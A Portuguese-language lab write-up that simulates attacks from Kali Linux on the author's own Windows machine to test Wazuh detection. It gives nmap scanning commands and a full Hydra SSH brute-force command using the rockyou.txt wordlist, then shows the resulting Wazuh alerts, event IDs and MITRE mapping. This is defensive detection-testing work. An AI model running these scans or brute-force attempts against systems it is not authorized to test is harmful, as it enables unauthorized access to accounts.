# 07 — Ataques com Kali Linux

> Simulação de ataques reais para testar a detecção do Wazuh.

---

## ⚠️ Aviso Legal

> Todos os ataques aqui documentados foram realizados **exclusivamente em ambiente controlado e isolado**, contra máquinas próprias. Realizar ataques em máquinas de terceiros sem autorização é **crime** (Lei 12.737/2012 — Lei Carolina Dieckmann).

---

## 🗺️ Fase 1 — Reconhecimento

### Descobrir hosts ativos na rede
```bash
# No Kali
nmap -sn 192.168.0.0/24
```

Saída esperada:
```
Nmap scan report for 192.168.0.102
Host is up (0.00036s latency).
MAC Address: 18:93:41:57:5C:1A (Intel Corporate)
```

**O que o Wazuh detecta:** o agente registra o tráfego de rede incomum.

---

## 🔍 Fase 2 — Enumeração

### Scan de portas no alvo
```bash
nmap -sS 192.168.0.102
```

Saída:
```
PORT   STATE SERVICE
22/tcp open  ssh
999 portas filtradas (firewall do Windows bloqueando)
MAC Address: 18:93:41:57:5C:1A (Intel Corporate)
```

### Scan completo com detecção de OS
```bash
nmap -A 192.168.0.102
```

**O que descobrimos:**
- Porta 22 aberta (SSH)
- OS: Windows 11
- Software: OpenSSH for Windows 9.5

---

## 💣 Fase 3 — Exploração (Brute Force SSH)

### Preparar a wordlist
```bash
# Descompactar o rockyou.txt (vem compactado no Kali)
sudo gunzip /usr/share/wordlists/rockyou.txt.gz

# Ver quantas senhas tem
wc -l /usr/share/wordlists/rockyou.txt
# Resultado: ~14 milhões de senhas
```

### O que é o rockyou.txt?
Arquivo com 14 milhões de senhas reais que vazaram em um hack de 2009 no site RockYou. É a wordlist mais usada em pentests porque contém senhas que pessoas realmente usam.

### Executar o brute force
```bash
hydra -l wills -P /usr/share/wordlists/rockyou.txt ssh://192.168.0.102 -t 4 -V
```

**Parâmetros explicados:**
| Parâmetro | Função |
|-----------|--------|
| `-l wills` | Usuário alvo |
| `-P rockyou.txt` | Arquivo de senhas |
| `ssh://192.168.0.102` | Protocolo e IP alvo |
| `-t 4` | 4 conexões paralelas |
| `-V` | Verbose — mostra cada tentativa |

### Resultado no Wazuh

Em minutos o dashboard mostrou:
- **21.555 tentativas** de autenticação falhadas
- Pico de **80.000 eventos** em 30 minutos
- Regra **100002** disparada: `Windows OpenSSH: Brute force attack detected`

---

## 📊 O que o Wazuh captura

### Eventos registrados durante o ataque

| EventID Windows | Descrição | Quantidade |
|-----------------|-----------|------------|
| 4625 | Falha de logon | 21.555+ |
| 4624 | Logon com sucesso (processo SSH) | 17 |
| 4634 | Logoff | Proporcional |

### MITRE ATT&CK mapeado automaticamente

| Técnica | ID MITRE | Descrição |
|---------|----------|-----------|
| Brute Force | T1110 | Tentativas de adivinhar credenciais |
| Valid Accounts | T1078 | Uso de contas válidas |

---

## 🔬 Analisando os Logs

### Ver alertas em tempo real no Ubuntu
```bash
sudo tail -f /var/ossec/logs/alerts/alerts.log | grep "100001\|100002"
```

### Filtrar por IP do atacante
```bash
sudo grep "192.168.0.106" /var/ossec/logs/alerts/alerts.log | tail -10
```

### Ver no Dashboard

1. Acesse `https://192.168.0.103`
2. Vá em **Threat Hunting > Events**
3. Filtre por `rule.id: 100002`
4. Observe os alertas com IP de origem `192.168.0.106`

---

## 🗺️ Fluxo completo do ataque

```
Kali Linux                    Windows (alvo)              Wazuh (Ubuntu)
    │                              │                            │
    │  nmap -sS 192.168.0.102      │                            │
    │─────────────────────────────►│                            │
    │                              │                            │
    │  hydra brute force SSH       │                            │
    │─────────────────────────────►│  falha de logon (4625)     │
    │  21.555 tentativas           │───────────────────────────►│
    │                              │                            │ alerta 100001
    │                              │                            │ (5 vezes por seg)
    │                              │                            │
    │                              │                            │ alerta 100002
    │                              │                            │ BRUTE FORCE!
    │                              │                            │
    │  conexão bloqueada ◄─────────────────────────────────────│
    │  UFW DENY 192.168.0.106      │                            │
```
